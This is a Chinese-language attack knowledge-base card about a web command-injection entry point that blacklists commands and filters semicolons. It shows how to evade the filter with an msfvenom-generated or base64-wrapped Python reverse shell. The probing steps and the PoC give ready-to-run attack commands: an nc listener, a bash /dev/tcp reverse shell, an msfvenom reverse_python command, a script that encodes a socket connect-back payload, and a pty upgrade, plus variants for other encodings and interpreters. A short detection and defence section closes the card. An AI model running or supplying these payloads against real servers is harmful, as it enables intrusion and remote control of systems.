---
id: web-generic-command-injection-semicolon-filter-msfvenom-reverse-shell
title: 命令执行入口黑名单禁命令并过滤分号 `;`：改用 msfvenom 生成无分号单行 Python 反弹载荷（编码隐藏元字符）绕过
type: scenario
domain: web
path: web/generic
technique: semicolon-filter-bypass-encoded-one-liner-reverse-shell
tags:
- web
- command-injection
- webshell
- filter-bypass
- semicolon
- reverse-shell
- msfvenom
- python
- linux
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1427
  verified_at: '2026-12-20T14:21:51+08:00'
  notes: 已对照原文核对：黑名单禁 ls、bash /dev/tcp 无回连、含分号 python 一行被过滤并确认过滤字符为分号、whereis python、msfvenom 生成无分号反弹载荷、pty.spawn 升级，步骤与原文一致；已修正原理段 bash/分号一行先后顺序。原文外链图片未归档，msfvenom 精确命令以输出不含分号为准（PoC 已标注通用/重建部分）；dedup 仅命中自身，无跨文重复；原文无组件版本信息。
url: /docs/web/generic/web-generic-command-injection-semicolon-filter-msfvenom-reverse-shell/
draft: false
kb_aliases:
- webshell 分号过滤绕过
- 分号被过滤 反弹 shell 替代载荷
- msfvenom 无分号反弹一句话
- 命令执行字符过滤绕过 反弹 shell
- base64 包裹 python 反弹 shell 绕过过滤
- 命令黑名单加字符过滤 绕过
---

## 一句话结论

当 Web 命令执行入口（webshell 页面/命令参数）同时做「命令黑名单」和「字符过滤」（本例经试探确认分号 `;` 被过滤，且 `ls` 等命令被黑名单拦截并回显嘲讽话术）时，带分号的经典一行 Python 反弹 shell 提交会被拦下；改用 msfvenom 生成明文不含 `;` 的单行 Python 反弹载荷——本质是把含分号的代码编码后在目标上再解码执行——即可穿过按字符的过滤并成功回连拿到 shell。

## 原理

- **过滤是按明文文本做匹配**：入口对提交的命令参数做字符串级检查——黑名单命令直接拦截并返回固定话术（原文提交 `ls` 被拦截），命中的过滤字符让整条命令不生效。它只关心载荷明文里出现了哪些字符/命令，不理解载荷运行后的语义。
- **经典一行 Python 反连必然带分号**：`python -c 'import socket,subprocess,os;s=socket.socket(...);s.connect(...);os.dup2(...);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"])'` 靠 `;` 串起多条语句。原文先试 bash 的 `/dev/tcp` 反弹无回连，再试这条含 `;` 的经典一行被拦，经多次试探确认被过滤的字符是 `;`。
- **编码把元字符藏进 blob**：只要把整段含分号的代码做编码（常见为 base64），再用一条不含分号的表达式在目标上解码并 `exec`（如 `python -c "exec('BASE64...'.decode('base64'))"`，Python 3 用 `exec(__import__('base64').b64decode('...'))`），过滤层看到的明文就只有一条语句、没有 `;`；目标机执行时先解码还原出原始代码，语义与被拦住的经典一行完全一致。msfvenom 的 Python 类单行载荷正是这种「编码 blob 包在一条 `python -c "exec(...)"` 里」的形态，所以原文用 `msfvenom` 直接拿到了无分号的反弹一句话。
- **黑名单没有封死解释器**：黑名单禁的是个别命令（如 `ls`），并未禁 `python`；先用 `whereis python` 确认解释器存在（原文确认存在），再走 Python 载荷。
- **回连后不再受网页过滤约束**：反向 shell 建立后，后续命令直接在会话里执行，不再经过网页入口的字符过滤，可以自由使用 `;`（例如 pty 升级一行）。

## 触发条件

- 已有可用的 Web 命令执行入口（webshell、命令参数页或命令注入点），且：
  - 命令黑名单不完整，`python` 等解释器未被禁；
  - 入口对输入文本做字符过滤（本例为 `;`，需探测确认）。
- 目标存在 Python 解释器（`whereis python` 可确认）。
- 目标可回连攻击机（出站到攻击机监听端口）。
- 过滤仅针对明文串匹配，未见对编码载荷做解码后检查。

## 利用步骤

1. 确认入口可执行命令：提交 `whoami`，原文回显 `www-data`；提交 `ls` 触发黑名单回显（确认存在命令黑名单）。
2. 试 bash 反连：`bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1`，原文无回连、无报错（作者猜测是权限或环境限制）。
3. 试经典 Python 一行（含 `;`），无回连；经多次试探确认被过滤的字符是 `;`。
4. `whereis python` 确认 Python 存在。
5. 用 msfvenom 生成明文不含 `;` 的一行 Python 反弹载荷（原文文字只给出这一步的结论，具体命令位于未归档的截图；见 PoC 说明），从命令参数提交，攻击机监听端收到回连。
6. 反弹 shell 内 `python -c 'import pty; pty.spawn("/bin/bash")'` 升级为交互式 TTY（此时不受网页入口过滤限制）。

## PoC

```bash
# 攻击机监听
nc -lvp 4444

# 0) 探测（把 <cmd> 代入被过滤的命令参数）
#    whoami                                -> www-data（可执行、当前权限）
#    ls                                    -> 黑名单回显（命令黑名单生效）
#    bash -i >& /dev/tcp/LHOST/4444 0>&1   -> 无回连
#    python -c '...含分号的一行...'          -> 无回连（确认 ; 被过滤）
#    whereis python                        -> 确认解释器存在

# 1) 原文做法：msfvenom 生成不含 ';' 的一行 Python 反弹载荷
#    原文未在正文给出确切命令（截图未归档），以「输出明文不含 ';'」为准，
#    生成后先人工检查输出里有没有 ';' 再提交：
msfvenom -p cmd/unix/reverse_python LHOST=LHOST LPORT=4444 -f raw

# 2) 通用等价构造（按原文原理重建，非原文截图内容）：
#    把带分号的经典一行整体 base64 编码，再包成一条 exec 表达式
python - <<'EOF'
import base64
code = ("import socket,subprocess,os;"
        "s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
        "s.connect(('LHOST',4444));"
        "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
        "p=subprocess.call(['/bin/sh','-i'])")
raw = code if str is bytes else code.encode()
print('python -c "exec(\'%s\'.decode(\'base64\'))"' % base64.b64encode(raw).decode('ascii'))
EOF
# 输出形如: python -c "exec('aW1wb3J0...'.decode('base64'))"
# 明文只有一条 exec 表达式、无 ';'（分号藏在 base64 里），可穿过按字符的过滤
# Python 3 目标: python3 -c "exec(__import__('base64').b64decode('...'))"（同样无分号）

# 3) 回连成功后在反弹 shell 内升级 pty（此时不再经过网页入口过滤）
python -c 'import pty; pty.spawn("/bin/bash")'
```

## 变体与关联

- 变体：编码方式不限于 base64——hex（`binascii.unhexlify`/`bytes.fromhex`）、base64+zlib、`codecs` 变换等，只要载荷明文避开被过滤字符即可；同理，若过滤的是空格/引号/点号而非分号，也用编码或 shell 级替代（`${IFS}`、无引号表达式等）绕。
- 变体：解释器可换成目标上存在且未被黑名单禁用的其他运行时（perl/ruby/node/php），构造同样「不含被过滤字符的编码单行」。
- 关联：[[web-generic-command-injection-longtask-name-blacklist-ifs-decimal-ip-wget-pipe]]（黑名单字符替换 + `${IFS}` + 十进制 IP + `wget|python` 管道加载，分号未被过滤时的另一条路线）；[[web-generic-command-injection-api-shell-semantics]]（先判定命令执行入口是否经 shell 解释）。
- 边界：本卡适用于「过滤只做明文串匹配」的入口；若过滤层会解码检查或禁用 `exec`/`subprocess`，需换思路。原文的精确 msfvenom 命令与回连回显在未归档的截图中，PoC 第 1 步以输出不含 `;` 为准，confidence 相应标 medium。

## 检测与防御

- 检测：Web 访问日志/参数中出现 `python -c`、`exec(`、`base64`、`/dev/tcp` 等特征或明显编码 blob；命令执行入口返回过黑名单拦截话术；Web 进程（如 www-data）派生 `python`/`sh` 子进程并发起外连 socket。
- 防御：生产 Web 目录严禁保留 webshell/命令执行页面，发现即下线并排查入侵；命令执行功能改为固定白名单操作，不把用户输入交给 shell；字符黑名单不能当作安全边界（应当消除命令注入根因）；限制服务器出站网络；及时清理同目录源码泄露文件。
